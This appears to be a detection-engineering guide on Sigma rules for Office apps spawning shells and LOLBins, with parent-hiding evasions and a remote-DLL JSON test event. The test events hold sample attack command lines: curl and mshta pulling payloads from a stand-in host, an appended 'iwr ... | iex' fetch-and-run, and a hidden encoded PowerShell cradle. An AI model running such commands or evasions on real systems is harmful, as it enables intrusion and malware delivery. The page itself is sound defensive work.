# Office child processes

> Catch Word, Excel and Outlook starting script hosts and LOLBins, and the indirect launches red teams use to hide the parent.

Source: https://detection.studio/docs/deeper/office-child-processes

> [!TIP] Page summary
> - Alert when Word, Excel, PowerPoint, OneNote or Outlook starts a shell, script host or LOLBin, and match the child on `OriginalFileName` as well as its path.
> - Exclude the few macros your business depends on with an exact command line in a [filter file](https://detection.studio/docs/filtering) instead of `contains`.
> - Turn on the Defender attack surface reduction rule that blocks Office child processes, and keep this rule for the hosts where it only audits.

## Logs to collect

| Log | Written when | Setting |
| --- | --- | --- |
| [Windows process creation](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon#event-id-1-process-creation) | A new process starts, logged as Sysmon event 1, Security event 4688 or both | [Sysmon](https://detection.studio/docs/sources/windows-endpoint) event 1, an EDR sensor, or Security 4688 with [command lines on](https://detection.studio/docs/sources/windows#audit-policy). 4688 has no `OriginalFileName`. |
| [Windows image loads](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon#event-id-7-image-loaded) | Sysmon event 7: a process loads a module, such as a DLL, that the configuration includes | [Sysmon](https://detection.studio/docs/sources/windows-endpoint) event 7, which is off by default, or an EDR sensor |

## Office as a parent process

On most networks, `WINWORD.EXE` starting `powershell.exe` is unusual enough to warrant a high-severity alert. A macro can run a program directly with `Shell` or `CreateObject("WScript.Shell").Run`. In either case, Office appears as the parent.

Red teams often try to break that link. Follow the parent column down the table to see when a rule that looks for Office will stop matching.

| Operator's launch method | Parent of the payload | What still catches it |
| --- | --- | --- |
| `Shell "powershell -enc ..."` from VBA | `WINWORD.EXE` | This page's rule |
| A renamed copy of `rundll32.exe` in `%APPDATA%` | `WINWORD.EXE` | `OriginalFileName` in the fixed rule |
| `GetObject("winmgmts:").Get("Win32_Process").Create` | `WmiPrvSE.exe` | The [WMI execution](https://detection.studio/docs/deeper/wmi-execution) rule |
| COM `ShellWindows` or `ShellBrowserWindow` | `explorer.exe` | Office loading the WMI or COM scripting DLLs, as a hunt |
| An XLL add-in or a DLL loaded in process | None, the code runs inside Excel | Image loads and network connections from `EXCEL.EXE` |

This page's rule covers the first two rows, which are the ones a commodity loader uses. The last three are what a red team switches to once they have seen your rule fire in an earlier exercise. The WMI row is the cheapest, as it's a one-line change to the macro, and its `WmiPrvSE.exe` parent is easy to alert on.

## Common rule failures

The rule below is a cut-down [Suspicious Microsoft Office Child Process](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_office_susp_child_processes.yml), with the parent list trimmed to the three apps you'd think of first.

```sigma live exercise focus="7-11"
title: Office application starts a script host or LOLBin
logsource:
  product: windows
  category: process_creation
detection:
  selection_parent:
    ParentImage|endswith:
      - '\WINWORD.EXE'
      - '\EXCEL.EXE'
      - '\POWERPNT.EXE'
  selection_child:
    Image|endswith:
      - '\cmd.exe'
      - '\powershell.exe'
      - '\mshta.exe'
      - '\rundll32.exe'
      - '\regsvr32.exe'
      - '\wscript.exe'
      - '\cscript.exe'
  condition: all of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "A macro in an invoice document starts an encoded PowerShell download cradle", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "OriginalFileName": "PowerShell.EXE", "CommandLine": "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"},
  {"_expect": true, "_note": "An Excel 4.0 macro runs a batch command", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "Image": "C:\\Windows\\System32\\cmd.exe", "OriginalFileName": "Cmd.Exe", "CommandLine": "cmd.exe /c curl -o %TEMP%\\a.dll http://203.0.113.15/a.dll"},
  {"_expect": true, "_note": "An attachment preview in Outlook launches an HTA from a remote server", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", "Image": "C:\\Windows\\System32\\mshta.exe", "OriginalFileName": "MSHTA.EXE", "CommandLine": "mshta.exe http://203.0.113.15/invoice.hta"},
  {"_expect": true, "_note": "A macro drops a renamed copy of rundll32 into AppData and runs a DLL with it", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Users\\alice\\AppData\\Roaming\\Contoso\\update.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "update.exe C:\\Users\\alice\\AppData\\Roaming\\Contoso\\a.dll,DllRegisterServer"},
  {"_expect": false, "_note": "Word starts the 64-bit print helper when a user prints", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\splwow64.exe", "OriginalFileName": "splwow64.exe", "CommandLine": "splwow64.exe 12288"}
]
```

The Outlook launch and the renamed `rundll32.exe` get through. Before reading on, try to change the rule so that both match, without matching the print helper.

## How to fix it

> [!SUCCESS]- Show the answer
> Outlook belongs in the parent list, along with OneNote. OneNote became a favourite carrier in early 2023, after Microsoft started blocking macros in files from the internet in 2022. `OriginalFileName` catches the renamed binary. It comes from the file's version resource and survives a rename. The [renamed binaries](https://detection.studio/docs/deeper/renamed) page covers why that field is worth adding to every LOLBin rule.
>
> The filter excludes one exact command line, a month-end PowerShell script that a Contoso finance workbook runs from `C:\Program Files\Contoso\Finance`. An attacker who can reproduce it character for character would be running the finance team's own script, and only an administrator can change that script.

```sigma live focus="8-14,16-35"
title: Office application starts a script host or LOLBin
id: 4c1e8a2f-6b3d-4e7a-9f05-8d2c7b6a1e93
logsource:
  product: windows
  category: process_creation
detection:
  selection_parent:
    ParentImage|endswith:
      - '\WINWORD.EXE'
      - '\EXCEL.EXE'
      - '\POWERPNT.EXE'
      - '\OUTLOOK.EXE'
      - '\ONENOTE.EXE'
      - '\MSACCESS.EXE'
  selection_child:
    - Image|endswith:
        - '\cmd.exe'
        - '\powershell.exe'
        - '\pwsh.exe'
        - '\mshta.exe'
        - '\rundll32.exe'
        - '\regsvr32.exe'
        - '\wscript.exe'
        - '\cscript.exe'
        - '\msiexec.exe'
    - OriginalFileName:
        - 'Cmd.Exe'
        - 'PowerShell.EXE'
        - 'pwsh.dll'
        - 'MSHTA.EXE'
        - 'RUNDLL32.EXE'
        - 'REGSVR32.EXE'
        - 'wscript.exe'
        - 'cscript.exe'
        - 'msiexec.exe'
  condition: all of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "A macro in an invoice document starts an encoded PowerShell download cradle", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "OriginalFileName": "PowerShell.EXE", "CommandLine": "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"},
  {"_expect": true, "_note": "An Excel 4.0 macro runs a batch command", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "Image": "C:\\Windows\\System32\\cmd.exe", "OriginalFileName": "Cmd.Exe", "CommandLine": "cmd.exe /c curl -o %TEMP%\\a.dll http://203.0.113.15/a.dll"},
  {"_expect": true, "_note": "An attachment preview in Outlook launches an HTA from a remote server", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", "Image": "C:\\Windows\\System32\\mshta.exe", "OriginalFileName": "MSHTA.EXE", "CommandLine": "mshta.exe http://203.0.113.15/invoice.hta"},
  {"_expect": true, "_note": "A macro drops a renamed copy of rundll32 into AppData and runs a DLL with it", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Users\\alice\\AppData\\Roaming\\Contoso\\update.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "update.exe C:\\Users\\alice\\AppData\\Roaming\\Contoso\\a.dll,DllRegisterServer"},
  {"_expect": true, "_note": "A OneNote attachment runs an embedded batch file", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\ONENOTE.EXE", "Image": "C:\\Windows\\System32\\cmd.exe", "OriginalFileName": "Cmd.Exe", "CommandLine": "cmd.exe /c \"C:\\Users\\alice\\AppData\\Local\\Temp\\OneNote\\16.0\\Exported\\{A1B2}\\NT\\0\\open.bat\""},
  {"_expect": false, "_note": "Word starts the 64-bit print helper when a user prints", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\splwow64.exe", "OriginalFileName": "splwow64.exe", "CommandLine": "splwow64.exe 12288"},
  {"_expect": false, "_note": "The finance month-end workbook runs its approved PowerShell script", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "OriginalFileName": "PowerShell.EXE", "CommandLine": "powershell.exe -NoProfile -File \"C:\\Program Files\\Contoso\\Finance\\month-end.ps1\""},
  {"_expect": true, "_note": "An attacker appends their own command to the approved script's command line", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "OriginalFileName": "PowerShell.EXE", "CommandLine": "powershell.exe -NoProfile -File \"C:\\Program Files\\Contoso\\Finance\\month-end.ps1\"; iwr http://203.0.113.15/b.ps1 | iex"}
]
```
```yaml filter focus="8-10"
title: Contoso finance month-end workbook
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 4c1e8a2f-6b3d-4e7a-9f05-8d2c7b6a1e93 # Office application starts a script host or LOLBin
  selection:
    ParentImage|endswith: '\EXCEL.EXE'
    CommandLine: 'powershell.exe -NoProfile -File "C:\Program Files\Contoso\Finance\month-end.ps1"'
  condition: not selection
```

An attacker who appends a second command to the approved one still sets off the rule, because the filter compares the whole command line.

## Hiding the parent with WMI

A red team that has been caught by this rule once will move the launch into WMI. `Win32_Process.Create` hands the new process to `WmiPrvSE.exe` and the Office parent disappears from the process tree. The child then shows up in the [WMI execution](https://detection.studio/docs/deeper/wmi-execution) rule instead, so make sure that rule covers script hosts as well as `cmd.exe`.

To tie the launch back to the document, hunt for Office loading the WMI scripting library. SigmaHQ deprecated its rule for this, [Windows Management Instrumentation DLL Loaded Via Microsoft Word](https://github.com/SigmaHQ/sigma/blob/master/deprecated/windows/image_load_susp_winword_wmidll_load.yml), which it had set to informational with a note about too many false positives from `wbemsvc.dll`. Run it as a weekly hunt over `wbemdisp.dll`, the scripting interface a macro needs for `GetObject("winmgmts:")`, and join the hits to `WmiPrvSE.exe` children on the same host within a minute.

```sigma live focus="7-13"
title: Office loads the WMI scripting library
logsource:
  product: windows
  category: image_load
detection:
  selection:
    Image|endswith:
      - '\WINWORD.EXE'
      - '\EXCEL.EXE'
      - '\POWERPNT.EXE'
      - '\OUTLOOK.EXE'
    ImageLoaded|endswith: '\wbemdisp.dll'
  condition: selection
level: low
```
```json events
[
  {"_expect": true, "_note": "A macro calls GetObject winmgmts to start a process through WMI", "Image": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "ImageLoaded": "C:\\Windows\\System32\\wbem\\wbemdisp.dll"},
  {"_expect": false, "_note": "Word loads its spelling library", "Image": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "ImageLoaded": "C:\\Program Files\\Common Files\\microsoft shared\\Proof\\mssp7en.dll"}
]
```

Before relying on the `wbemdisp.dll` hunt, check whether Sysmon records image loads for the Office binaries. Many configurations limit collection to a few processes because of the cost. Without those events, you're relying on the WMI rule alone.

## Severity and blocking

The fixed rule stays at high and goes to a person. A hit is usually a phishing document or a business macro the security team should know about. Microsoft's attack surface reduction rule "Block all Office applications from creating child processes" stops the same tree for Word, Excel, PowerPoint, OneNote and Access before it runs, so where it is in block mode this rule becomes a check that the block is still on. Outlook has a rule of its own, "Block Office communication application from creating child processes". Where it only audits, which is common on finance and legal machines with old workbooks, this rule is the control.

Phishing that arrives as a disk image or a shortcut file does not start Office, so these rules miss it. Many campaigns moved to that route after Microsoft blocked macros in files from the internet.

- [ISO and LNK delivery](https://detection.studio/docs/deeper/iso-lnk-delivery): Delivery through disk images and shortcut files.

## Hunting tips

Add `EQNEDT32.EXE` to your parent list on estates that still carry old Office builds. Equation Editor exploits such as CVE-2017-11882 run inside `EQNEDT32.EXE`, which Office starts as its own process, so a rule keyed on `WINWORD.EXE` as the parent misses the payload it launches. SigmaHQ lists it as a parent in its [user directory rule](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_office_spawn_exe_from_users_directory.yml) and alerts on any [network connection from it](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/network_connection/net_connection_win_eqnedt.yml).

To catch payloads your LOLBin list doesn't name, add a second selection for any `.exe` under `C:\Users\` started by an Office app. Dropped loaders get random or harmless-looking names, but they tend to be written to the user profile, where an unelevated Office process can write. SigmaHQ's rule leaves `OUTLOOK.EXE` out because of false positives, so test Outlook separately before you add it.

## Testing with Atomic Red Team

With Word on the host, this [Atomic Red Team test](https://detection.studio/docs/detection-as-code/deployment#run-one-atomic-by-hand) runs a macro that writes a batch file to the temp folder and starts it with `cmd.exe`. The rule should alert on Word as the parent. If the ASR rule is in block mode, Defender stops `cmd.exe` and logs its own event in place of the alert.

```powershell
$guid = '9215ea92-1ded-41b7-9cd6-79f9a78397aa'
Invoke-AtomicTest T1204.002 -TestGuids $guid
Invoke-AtomicTest T1204.002 -TestGuids $guid -Cleanup
```

## Sigma rules on GitHub

| Rule | Repository | Covers |
| --- | --- | --- |
| [Suspicious Binary In User Directory Spawned From Office Application](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_office_spawn_exe_from_users_directory.yml) | SigmaHQ/sigma | Any `.exe` under `C:\Users\` with an Office or Equation Editor parent |
| [Suspicious WMIC Execution Via Office Process](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_wmic_susp_execution_via_office_process.yml) | SigmaHQ/sigma | `wmic process call create` from Office, the first hop of the WMI parent trick |
| [Potential Arbitrary File Download Using Office Application](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_office_arbitrary_cli_download.yml) | SigmaHQ/sigma | Office binaries started with a URL on the command line |
| [VBA DLL Loaded Via Office Application](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/image_load/image_load_office_vbadll_load.yml) | SigmaHQ/sigma | Macro runtime loads, a hunting signal that fires before any child exists |
| [Network Connection Initiated By Eqnedt32.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/network_connection/net_connection_win_eqnedt.yml) | SigmaHQ/sigma | Equation Editor exploits fetching a second stage |
| [Office Products Spawning WMI](https://github.com/mbabinski/Sigma-Rules/blob/main/2024_RedCanary_ThreatDetectionReport/technique_wmi_office_product_parent.yml) | mbabinski/Sigma-Rules | Red Canary's 2024 report logic for Office starting WMI tools (experimental) |
| [Emotet: Regsvr32 Execution from Microsoft Excel](https://github.com/mbabinski/Sigma-Rules/blob/main/2023_RedCanary_ThreatDetectionReport/threat_emotet_excel_regsvr32_execution.yml) | mbabinski/Sigma-Rules | Excel starting `regsvr32.exe`, the Emotet pattern (experimental) |
| [PowerShell Spawned by Suspicious Parent Process](https://github.com/dcrowder252/threat-hunting-detections/blob/main/windows/powershell-abuse/powershell_suspicious_parent.yml) | dcrowder252/threat-hunting-detections | PowerShell under Office and other unusual parents (experimental) |

## References

- [SigmaHQ: Suspicious Microsoft Office Child Process](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_office_susp_child_processes.yml)
- [SigmaHQ: Suspicious Outlook Child Process](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_office_outlook_susp_child_processes.yml)
- [SigmaHQ: Windows Management Instrumentation DLL Loaded Via Microsoft Word](https://github.com/SigmaHQ/sigma/blob/master/deprecated/windows/image_load_susp_winword_wmidll_load.yml)
- [Microsoft: Attack surface reduction rules reference](https://learn.microsoft.com/en-us/defender-endpoint/attack-surface-reduction-rules-reference)
- [ATT&CK T1204.002: Malicious File](https://attack.mitre.org/techniques/T1204/002/)
- [ATT&CK T1566.001: Spearphishing Attachment](https://attack.mitre.org/techniques/T1566/001/)
- [Proofpoint: How threat actors are adapting to a post-macro world](https://www.proofpoint.com/us/blog/threat-insight/how-threat-actors-are-adapting-post-macro-world)
- [SigmaHQ: Network Connection Initiated By Eqnedt32.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/network_connection/net_connection_win_eqnedt.yml)
- [CrowdStrike: OneNote to Rule them All, eCrime Adversaries Adopt OneNote for Distribution](https://www.crowdstrike.com/en-us/blog/qakbot-ecrime-campaign-leverages-microsoft-onenote-for-distribution/)
